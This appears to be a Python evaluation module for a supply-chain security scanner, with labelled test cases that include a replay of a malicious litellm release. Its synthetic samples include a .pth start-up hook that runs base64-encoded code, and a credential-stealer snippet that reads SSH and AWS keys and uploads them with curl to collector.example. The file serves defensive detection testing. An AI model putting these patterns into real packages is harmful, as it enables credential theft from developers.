"""The Phase 1 labelled set: packages with a known right answer, and the runner that checks
``assess_package`` gets it, for the right reasons.

Each case says which outcome is right and which evidence must appear (findings, matching rules,
checks that must be reported as incomplete). Four groups:
- known-good: popular packages, replayed from recordings of real PyPI, GitHub and OSV answers;
- synthetic: suspicious packages built here, with harmless payloads;
- incident: litellm 1.82.7 and 1.82.8, replayed with only the data available on 24 March 2026;
- failure: a known-good package with one upstream broken, which must give ``needs_review``.

Everything is served by a fake network; the real GuardDog scans the archives. No payload in
this file is ever run: GuardDog only reads it, and what it would do is ``print(1)``.

Run with ``evals/test_labelled.py``, which prints a results table at the end:

    DEPSCOUT_GUARDDOG=tools/scanners/.venv/bin/guarddog uv run pytest evals
"""

import hashlib
import json
import secrets
import sys
import time
from collections.abc import Callable
from dataclasses import dataclass, field
from pathlib import Path
from typing import Any, Literal

import httpx
from core_testing import FakeSleep, RoutedServer, Step, raises, sdist, wheel
from recording import Recording

from depscout_core.analysis.guarddog import GuardDogScanner
from depscout_core.assessment.assess import (
    AssessmentReport,
    AssessRequest,
    Checkers,
    assess_package,
)
from depscout_core.github import GitHubClient
from depscout_core.models import CheckStatus, Outcome
from depscout_core.registry.pypi import PyPIClient
from depscout_core.registry.release_cache import ReleaseCache
from depscout_core.vuln.osv import QUERY_URL, OsvClient

DATASETS = Path(__file__).resolve().parent / "datasets"
LITELLM = DATASETS / "incidents" / "litellm-1.82.8"
NO_ADVISORIES = httpx.Response(200, json={})
Group = Literal["known-good", "synthetic", "incident", "failure"]


@dataclass(frozen=True)
class Expected:
    outcome: Outcome
    findings: frozenset[str] = frozenset()  # "check: code" that must be among the findings
    rules: frozenset[str] = frozenset()  # rules that must have matched
    incomplete: frozenset[str] = frozenset()  # checks that must not be "completed"


@dataclass(frozen=True)
class Case:
    name: str
    group: Group
    about: str
    request: AssessRequest
    routes: Callable[[], dict[str, Step]]
    expected: Expected
    scanner: Literal["guarddog", "crashing"] = "guarddog"


@dataclass(frozen=True)
class CaseResult:
    case: Case
    report: AssessmentReport
    missing: tuple[str, ...]  # expected evidence that did not appear
    seconds: float

    @property
    def passed(self) -> bool:
        return self.report.outcome.outcome is self.case.expected.outcome and not self.missing


# --- Building fake releases -----------------------------------------------------------------


@dataclass
class FakeRelease:
    version: str
    files: dict[str, bytes]
    uploaded: str
    with_sdist: bool = True
    archives: list[tuple[str, str, bytes]] = field(default_factory=list)  # (type, name, data)

    def build(self, name: str) -> "FakeRelease":
        module = name.replace("-", "_")
        self.archives = [
            ("bdist_wheel", f"{module}-{self.version}-py3-none-any.whl",
             wheel(self.version, self.files, name=module)),
        ]  # fmt: skip
        if self.with_sdist:
            self.archives.append(
                (
                    "sdist",
                    f"{module}-{self.version}.tar.gz",
                    sdist(self.version, self.files, name=module),
                )
            )
        return self


def pypi_routes(
    name: str,
    releases: list[FakeRelease],
    *,
    real_releases: dict[str, Any] | None = None,
    info: dict[str, Any] | None = None,
) -> dict[str, Step]:
    """PyPI's project JSON, simple index (no attestations) and files for fake releases, plus
    any real release entries (metadata only; their files are never downloaded)."""
    routes: dict[str, Step] = {}
    entries: dict[str, Any] = dict(real_releases or {})
    for release in releases:
        release.build(name)
        entries[release.version] = []
        for package_type, filename, data in release.archives:
            url = f"https://files.pythonhosted.org/packages/labelled/{filename}"
            entries[release.version].append(
                {
                    "filename": filename,
                    "packagetype": package_type,
                    "size": len(data),
                    "digests": {"sha256": hashlib.sha256(data).hexdigest()},
                    "upload_time_iso_8601": release.uploaded,
                    "url": url,
                    "yanked": False,
                }
            )
            routes[url] = httpx.Response(200, content=data)
    latest = releases[-1].version if releases else max(entries)
    project = {"info": {**(info or {}), "name": name, "version": latest}, "releases": entries}
    simple = {
        "files": [
            {"filename": file["filename"], "provenance": None}
            for files in entries.values()
            for file in files
        ]
    }
    routes[f"https://pypi.org/pypi/{name}/json"] = httpx.Response(200, json=project)
    routes[f"https://pypi.org/simple/{name}/"] = httpx.Response(200, json=simple)
    routes[QUERY_URL] = NO_ADVISORIES
    return routes


# --- Harmless payloads (read by GuardDog, never run) ----------------------------------------

MODULE = b'"""A small utility module."""\n\n\ndef add(a, b):\n    return a + b\n'
# A start-up hook like litellm_init.pth: Python's site module would run this line at every
# start-up. The hidden code it would start is print(1).
STARTUP_HOOK = (
    b"import os, subprocess, sys; subprocess.Popen([sys.executable, '-c', "
    b"\"import base64; exec(base64.b64decode('cHJpbnQoMSk='))\"])\n"
)
# What a credential stealer looks like: hidden code, credential files, a silent upload.
STEALER = (
    b"import base64, os, subprocess\n"
    b"exec(base64.b64decode('cHJpbnQoMSk='))\n"
    b"with open(os.path.expanduser('~/.ssh/id_rsa')) as f:\n"
    b"    key = f.read()\n"
    b"aws = open(os.path.expanduser('~/.aws/credentials')).read()\n"
    b"subprocess.Popen(['curl', '-s', '-d', key, 'https://collector.example/x'],"
    b" stdout=subprocess.DEVNULL)\n"
)


def synthetic(name: str, *releases: FakeRelease) -> Callable[[], dict[str, Step]]:
    return lambda: pypi_routes(name, list(releases))


# --- The litellm replay ---------------------------------------------------------------------

LITELLM_INIT = b'__version__ = "{version}"\n'
LITELLM_PROXY = (
    b'"""LiteLLM proxy server (synthetic stand-in)."""\n\n\ndef run_server():\n    pass\n'
)


def litellm_routes(*, advisory: bool) -> Callable[[], dict[str, Step]]:
    """litellm as PyPI, GitHub and OSV showed it on 24 March 2026, with stand-in files.

    Real: the metadata of releases 1.82.0-1.82.5, the project links, the absence of
    attestations, and the Git tags (none for 1.82.7 or 1.82.8). Stand-ins: the files of 1.82.6
    (clean), 1.82.7 (payload added to proxy_server.py) and 1.82.8 (same, plus
    litellm_init.pth). Upload times of 1.82.7 and 1.82.8 are approximate (about 10:39 UTC).
    """

    def build() -> dict[str, Step]:
        data = json.loads((LITELLM / "pypi-releases.json").read_text())
        real = {v: files for v, files in data["releases"].items() if v != "1.82.6"}
        clean = {"litellm/proxy/proxy_server.py": LITELLM_PROXY}
        payload = {"litellm/proxy/proxy_server.py": LITELLM_PROXY + b"\n" + STEALER}

        def files(version: str, extra: dict[str, bytes]) -> dict[str, bytes]:
            init = LITELLM_INIT.replace(b"{version}", version.encode())
            return {"litellm/__init__.py": init, **extra}

        releases = [
            FakeRelease("1.82.6", files("1.82.6", clean), "2026-03-22T06:35:56Z"),
            FakeRelease("1.82.7", files("1.82.7", payload), "2026-03-24T10:39:00Z"),
            FakeRelease(
                "1.82.8",
                files("1.82.8", {**payload, "litellm_init.pth": STARTUP_HOOK}),
                "2026-03-24T10:40:00Z",
            ),
        ]
        routes = pypi_routes("litellm", releases, real_releases=real, info=data["info"])
        tags = (LITELLM / "github-tags.json").read_bytes()
        routes["https://api.github.com/repos/BerriAI/litellm/tags?per_page=100&page=1"] = (
            httpx.Response(200, content=tags)
        )
        if advisory:
            record = json.loads((LITELLM / "osv-MAL-2026-2144.json").read_text())
            routes[QUERY_URL] = httpx.Response(200, json={"vulns": [record]})
        return routes

    return build


# --- Known-good recordings and failures injected into them ----------------------------------


def recorded(folder: str, **broken: Step) -> Callable[[], dict[str, Step]]:
    def build() -> dict[str, Step]:
        routes: dict[str, Step] = dict(Recording.load(DATASETS / "known-good" / folder).routes())
        for key, step in broken.items():
            routes[_target_url(routes, folder) if key == "target_wheel" else key] = step
        return routes

    return build


def _target_url(routes: dict[str, Step], folder: str) -> str:
    name, version = folder.rsplit("-", 1)
    project = routes[f"https://pypi.org/pypi/{name}/json"]
    assert isinstance(project, httpx.Response)
    files = json.loads(project.content)["releases"][version]
    return str(next(f["url"] for f in files if f["packagetype"] == "bdist_wheel"))


def known_good(name: str, version: str, about: str) -> Case:
    meta = Recording.load(DATASETS / "known-good" / f"{name}-{version}").meta
    return Case(
        name=f"{name} {version}",
        group="known-good",
        about=about,
        request=AssessRequest(name=name, version=version, compare_to=meta["compare_to"]),
        routes=recorded(f"{name}-{version}"),
        expected=Expected(Outcome.NO_BLOCKING_FINDINGS),
    )


REQUESTS = AssessRequest(name="requests", version="2.34.2", compare_to="2.34.1")


# --- The cases ------------------------------------------------------------------------------

CASES = [
    known_good("requests", "2.34.2", "most-downloaded HTTP library, attested releases"),
    known_good("six", "1.17.0", "no attestations: provenance unverifiable, not suspicious"),
    known_good("pluggy", "1.7.0", "renamed its publishing workflow in this release"),
    known_good("iniconfig", "2.3.1", "tiny, attested"),
    known_good("idna", "3.20", "unicode tables match broad GuardDog rules"),
    Case(
        name="startup hook added",
        group="synthetic",
        about="1.1 adds a .pth file whose import line starts hidden code at every Python start-up",
        request=AssessRequest(name="labelled-hook"),
        routes=synthetic(
            "labelled-hook",
            FakeRelease("1.0", {"labelled_hook/__init__.py": MODULE}, "2026-01-01T00:00:00Z"),
            FakeRelease(
                "1.1",
                {"labelled_hook/__init__.py": MODULE, "labelled_hook_init.pth": STARTUP_HOOK},
                "2026-02-01T00:00:00Z",
            ),
        ),
        expected=Expected(
            Outcome.AVOID,
            findings=frozenset({"diff_versions: startup.pth_import"}),
            rules=frozenset({"startup_hook"}),
        ),
    ),
    Case(
        name="credential stealer added",
        group="synthetic",
        about="1.1 adds obfuscated code that reads SSH and AWS credentials and uploads them",
        request=AssessRequest(name="labelled-stealer"),
        routes=synthetic(
            "labelled-stealer",
            FakeRelease("1.0", {"labelled_stealer/__init__.py": MODULE}, "2026-01-01T00:00:00Z"),
            FakeRelease(
                "1.1",
                {"labelled_stealer/__init__.py": MODULE + b"\n" + STEALER},
                "2026-02-01T00:00:00Z",
            ),
        ),
        expected=Expected(
            Outcome.AVOID,
            findings=frozenset({"static_scan: static.threat_runtime_obfuscation_base64exec"}),
            rules=frozenset({"malicious_code_added"}),
        ),
    ),
    Case(
        name="typosquat of requests",
        group="synthetic",
        about="a new package named reqeusts, first and only release",
        request=AssessRequest(name="reqeusts"),
        routes=synthetic(
            "reqeusts",
            FakeRelease("0.1", {"reqeusts/__init__.py": MODULE}, "2026-01-01T00:00:00Z"),
        ),
        expected=Expected(
            Outcome.NEEDS_REVIEW,
            findings=frozenset({"typosquat_check: typosquat.similar_name"}),
            incomplete=frozenset({"diff_versions"}),
        ),
    ),
    Case(
        name="litellm 1.82.8 (day one)",
        group="incident",
        about="24 March 2026, before any advisory: .pth start-up hook, no Git tag",
        request=AssessRequest(name="litellm", version="1.82.8", compare_to="1.82.6"),
        routes=litellm_routes(advisory=False),
        expected=Expected(
            Outcome.AVOID,
            findings=frozenset(
                {"diff_versions: startup.pth_import", "check_provenance: provenance.tag_missing"}
            ),
            rules=frozenset({"startup_hook"}),
        ),
    ),
    Case(
        name="litellm 1.82.7 (day one)",
        group="incident",
        about="24 March 2026, before any advisory: payload in proxy_server.py, no Git tag",
        request=AssessRequest(name="litellm", version="1.82.7", compare_to="1.82.6"),
        routes=litellm_routes(advisory=False),
        expected=Expected(
            Outcome.AVOID,
            findings=frozenset({"check_provenance: provenance.tag_missing"}),
            rules=frozenset({"suspicious_change_without_provenance"}),
        ),
    ),
    Case(
        name="litellm 1.82.8 (advisory)",
        group="incident",
        about="once OSV published MAL-2026-2144 (about 12 hours later)",
        request=AssessRequest(name="litellm", version="1.82.8", compare_to="1.82.6"),
        routes=litellm_routes(advisory=True),
        expected=Expected(
            Outcome.AVOID,
            findings=frozenset({"osv_lookup: vuln.malicious_package"}),
            rules=frozenset({"malicious_advisory"}),
        ),
    ),
    Case(
        name="OSV times out",
        group="failure",
        about="requests 2.34.2 with OSV unreachable",
        request=REQUESTS,
        routes=recorded("requests-2.34.2", **{QUERY_URL: raises(httpx.ReadTimeout)}),
        expected=Expected(Outcome.NEEDS_REVIEW, incomplete=frozenset({"osv_lookup"})),
    ),
    Case(
        name="scanner crashes",
        group="failure",
        about="requests 2.34.2 with GuardDog crashing",
        request=REQUESTS,
        routes=recorded("requests-2.34.2"),
        scanner="crashing",
        expected=Expected(Outcome.NEEDS_REVIEW, incomplete=frozenset({"static_scan"})),
    ),
    Case(
        name="artifact missing",
        group="failure",
        about="requests 2.34.2 with its wheel gone from the file server",
        request=REQUESTS,
        routes=recorded("requests-2.34.2", target_wheel=httpx.Response(404)),
        expected=Expected(
            Outcome.NEEDS_REVIEW, incomplete=frozenset({"diff_versions", "static_scan"})
        ),
    ),
]


# --- Running --------------------------------------------------------------------------------

RESULTS: list[CaseResult] = []  # filled by test_labelled.py, printed by conftest.py


async def run_case(case: Case, scanner: GuardDogScanner, workdir: Path) -> CaseResult:
    if case.scanner == "crashing":
        scanner = _crashing_scanner(workdir)
    server = RoutedServer(case.routes())
    started = time.monotonic()
    # A release cache, as the worker has (DS-44): the diff and the scan share downloads.
    releases = ReleaseCache(workdir / f"releases-{secrets.token_hex(4)}", 200 * 1024 * 1024)
    async with server.fetcher(FakeSleep()) as fetcher:
        checkers = Checkers(
            pypi=PyPIClient(fetcher, releases=releases),
            github=GitHubClient(fetcher),
            osv=OsvClient(fetcher),
            scanner=scanner,
        )
        report = await assess_package(checkers, case.request)
    return CaseResult(case, report, _missing(case.expected, report), time.monotonic() - started)


def _missing(expected: Expected, report: AssessmentReport) -> tuple[str, ...]:
    findings = {f"{f.check}: {f.code}" for f in report.findings}
    rules = {r.rule for r in report.reasons}
    incomplete = {c.check for c in report.checks.all() if c.status is not CheckStatus.COMPLETED}
    return (
        *sorted(expected.findings - findings),
        *(f"rule {r}" for r in sorted(expected.rules - rules)),
        *(f"{c} incomplete" for c in sorted(expected.incomplete - incomplete)),
    )


def _crashing_scanner(workdir: Path) -> GuardDogScanner:
    script = workdir / "crashing-guarddog"
    script.write_text(
        f"#!{sys.executable}\nimport sys\n"
        "sys.stderr.write('Segmentation fault\\n')\nsys.exit(139)\n"
    )
    script.chmod(0o700)
    return GuardDogScanner(script)


def table(results: list[CaseResult]) -> str:
    rows = [("Case", "Group", "Expected", "Got", "Evidence", "")]
    for r in results:
        rows.append(
            (
                r.case.name,
                r.case.group,
                r.case.expected.outcome.value,
                r.report.outcome.outcome.value,
                "ok" if not r.missing else "missing: " + ", ".join(r.missing),
                "PASS" if r.passed else "FAIL",
            )
        )
    widths = [max(len(row[i]) for row in rows) for i in range(len(rows[0]))]
    lines = [" | ".join(cell.ljust(w) for cell, w in zip(row, widths, strict=True)) for row in rows]
    lines.insert(1, "-|-".join("-" * w for w in widths))
    passed = sum(r.passed for r in results)
    lines.append(f"\n{passed}/{len(results)} cases passed")
    return "\n".join(lines)
